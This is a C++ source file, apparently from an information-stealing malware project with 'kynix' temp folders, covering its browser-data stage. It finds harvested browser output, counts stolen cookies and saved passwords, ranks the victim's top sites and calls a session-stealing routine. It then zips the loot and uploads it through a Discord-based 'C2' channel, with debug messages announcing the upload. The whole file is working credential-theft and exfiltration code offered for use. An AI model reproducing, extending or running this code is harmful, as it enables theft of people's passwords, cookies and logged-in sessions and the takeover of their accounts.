#include "browser_data.h"
#include "discord.h"
#include "session_stealer.h"
#include "utils.h"
#include "wallet_db.h"
#include <windows.h>
#include <winhttp.h>
#include <shellapi.h>
#include <fstream>
#include <sstream>
#include <filesystem>
#include <chrono>
#include <thread>
#include <algorithm>
#include <map>
#include <regex>

#pragma comment(lib, "winhttp.lib")

namespace browser_data {

static void find_files_recursive(const std::string& folder, const std::string& pattern, std::vector<std::string>& found_files) {
    if (!std::filesystem::exists(folder)) return;
    try {
        for (const auto& entry : std::filesystem::recursive_directory_iterator(folder)) {
            if (entry.is_regular_file()) {
                std::string filename = utils::to_lower(entry.path().filename().string());
                if (filename.find(utils::to_lower(pattern)) != std::string::npos) {
                    found_files.push_back(entry.path().string());
                }
            }
        }
    } catch (...) {}
}

BrowserAnalysis analyze_output_folder(const std::string& temp_dir) {
    BrowserAnalysis analysis = {0, 0, {}, ""};
    std::string output_folder = temp_dir + "\\output";
    
    if (!utils::dir_exists(output_folder)) {
        return analysis;
    }
    
    analysis.output_folder = output_folder;
    
    // Cookie Keywords
    std::vector<std::string> keywords = {"ads", "google", "facebook", "twitter", "login", "auth", "session", "stealer", ".com", "token"};
    
    // 1. Cookies
    std::vector<std::string> cookie_files;
    find_files_recursive(output_folder, "cookies", cookie_files);
    
    for (const auto& cookie_file : cookie_files) {
        std::ifstream file(cookie_file);
        if (file.is_open()) {
            std::string line;
            while (std::getline(file, line)) {
                if (line.empty() || line[0] == '#') continue;
                analysis.total_cookies++;
                
                // Extract domain (first column in Netscape format)
                size_t tab_pos = line.find('\t');
                if (tab_pos == std::string::npos) tab_pos = line.find(' ');
                
                if (tab_pos != std::string::npos) {
                    std::string domain = line.substr(0, tab_pos);
                    // Remove leading dot if present
                    if (!domain.empty() && domain[0] == '.') domain = domain.substr(1);
                    
                    if (!domain.empty()) {
                        analysis.keyword_counts[domain]++;
                    }
                }
            }
        }
    }
    
    // 2. Passwords / Logins (Targeted Detection)
    std::vector<std::string> target_password_files;
    find_files_recursive(output_folder, "passwords.txt", target_password_files);
    // Find any JSON file containing "passwords" in its name
    try {
        if (std::filesystem::exists(output_folder)) {
            for (const auto& entry : std::filesystem::recursive_directory_iterator(output_folder)) {
                if (entry.is_regular_file()) {
                    std::string filename = utils::to_lower(entry.path().filename().string());
                    if (filename.find("passwords") != std::string::npos && filename.find(".json") != std::string::npos) {
                        target_password_files.push_back(entry.path().string());
                    }
                }
            }
        }
    } catch (...) {}

    // Deduplicate files
    std::sort(target_password_files.begin(), target_password_files.end());
    target_password_files.erase(std::unique(target_password_files.begin(), target_password_files.end()), target_password_files.end());

    for (const auto& password_file : target_password_files) {
        std::ifstream file(password_file);
        if (file.is_open()) {
            std::stringstream buffer;
            buffer << file.rdbuf();
            std::string content = buffer.str();

            if (utils::to_lower(password_file).find(".json") != std::string::npos) {
                // JSON logic: Count entries by looking for user's suggested pattern {"url":
                std::regex url_pattern("\\{\"url\":");
                auto matches_begin = std::sregex_iterator(content.begin(), content.end(), url_pattern);
                auto matches_end = std::sregex_iterator();
                analysis.total_passwords += std::distance(matches_begin, matches_end);
            } else {
                // TXT logic: Count how many times the word "password" appears (case-insensitive)
                std::regex pass_pattern("password", std::regex_constants::icase);
                auto matches_begin = std::sregex_iterator(content.begin(), content.end(), pass_pattern);
                auto matches_end = std::sregex_iterator();
                analysis.total_passwords += std::distance(matches_begin, matches_end);
            }
        }
    }
    
    return analysis;
}

bool collect_browser_data(const std::string& working_dir) {
    utils::print_debug("[*] Step 2/14: Starting Browser Data Retrieval...");
    
    std::string working_temp = "";

    // 1. If working_dir is provided, check it first
    if (!working_dir.empty() && utils::dir_exists(working_dir)) {
        std::string out = working_dir + "\\output";
        if (utils::dir_exists(out)) {
            working_temp = working_dir;
        } else {
            utils::print_debug("[*] Local working_dir found, waiting for elevator output...");
            // Short wait for local output
            for (int i = 0; i < 6; i++) {
                std::this_thread::sleep_for(std::chrono::seconds(5));
                if (utils::dir_exists(out)) {
                    working_temp = working_dir;
                    break;
                }
            }
        }
    }

    // 2. Legacy Search Fallback (if working_dir failed or not provided)
    if (working_temp.empty()) {
        char temp_base[MAX_PATH];
        GetTempPathA(MAX_PATH, temp_base);
        std::string s_path = temp_base;
        if (!s_path.empty() && s_path.back() == '\\') s_path.pop_back();

        std::vector<std::string> search_roots = { s_path };
        size_t last_s = s_path.find_last_of("\\/");
        if (last_s != std::string::npos) {
            std::string parent = s_path.substr(0, last_s);
            if (utils::dir_exists(parent)) search_roots.push_back(parent);
        }

        utils::print_debug("[!] Local output not found. Searching all sessions...");
        for (int i = 0; i < 4; i++) {
            if (i > 0) std::this_thread::sleep_for(std::chrono::seconds(5));
            for (const auto& root : search_roots) {
                try {
                    for (const auto& entry : std::filesystem::directory_iterator(root)) {
                        if (entry.is_directory() && entry.path().filename().string().find("kynix_") == 0) {
                            std::string out = entry.path().string() + "\\output";
                            if (utils::dir_exists(out)) {
                                working_temp = entry.path().string();
                                break;
                            }
                        }
                    }
                } catch (...) {}
                if (!working_temp.empty()) break;
            }
            if (!working_temp.empty()) break;
        }
    }

    if (working_temp.empty()) {
        utils::print_debug("[!] No harvestable browser output found.");
        return false;
    }

    utils::print_debug("[✓] Found Active Session: " + working_temp);
    
    BrowserAnalysis analysis = analyze_output_folder(working_temp);
    if (analysis.output_folder.empty()) {
        utils::print_debug("[!] No harvestable browser data found in " + working_temp);
        return false;
    }

    utils::print_debug("[✓] Harvested: " + std::to_string(analysis.total_cookies) + " Cookies | " + std::to_string(analysis.total_passwords) + " Logins");

    session_stealer::steal_sessions(working_temp);

    std::string zip_path = working_temp + "\\Browser_Datas.zip";
    // Use robust zip helper
    if (!utils::zip_folder(working_temp + "\\output", zip_path)) {
        utils::print_debug("[!] Failed to create browser data zip!");
        return false;
    }

    if (utils::file_exists(zip_path)) {
        utils::print_debug("[*] Uploading Browser Archive to C2...");
        
        std::stringstream ss;
        ss << "🍪 Cookies: " << analysis.total_cookies << "\n";
        ss << "🔑 Passwords: " << analysis.total_passwords << "\n";
        
        // Add top keywords found in cookies
        std::vector<std::pair<std::string, int>> top_keywords;
        for (const auto& kv : analysis.keyword_counts) {
            if (kv.second > 0) top_keywords.push_back(kv);
        }
        std::sort(top_keywords.begin(), top_keywords.end(), [](const auto& a, const auto& b) {
            return a.second > b.second;
        });

        if (!top_keywords.empty()) {
            ss << "🔝 Top Sites: ";
            for (size_t i = 0; i < std::min((size_t)5, top_keywords.size()); ++i) {
                ss << "`" << top_keywords[i].first << "` (" << top_keywords[i].second << ")" 
                   << (i == std::min((size_t)5, top_keywords.size()) - 1 ? "" : ", ");
            }
        }

        bool success = discord::send_file_detailed(zip_path, "Browser_Data", ss.str());
        
        if (success) {
            utils::print_debug("[✓] Browser data sent to C2!");
            return true;
        }
    }

    return false;
}

} // namespace browser_data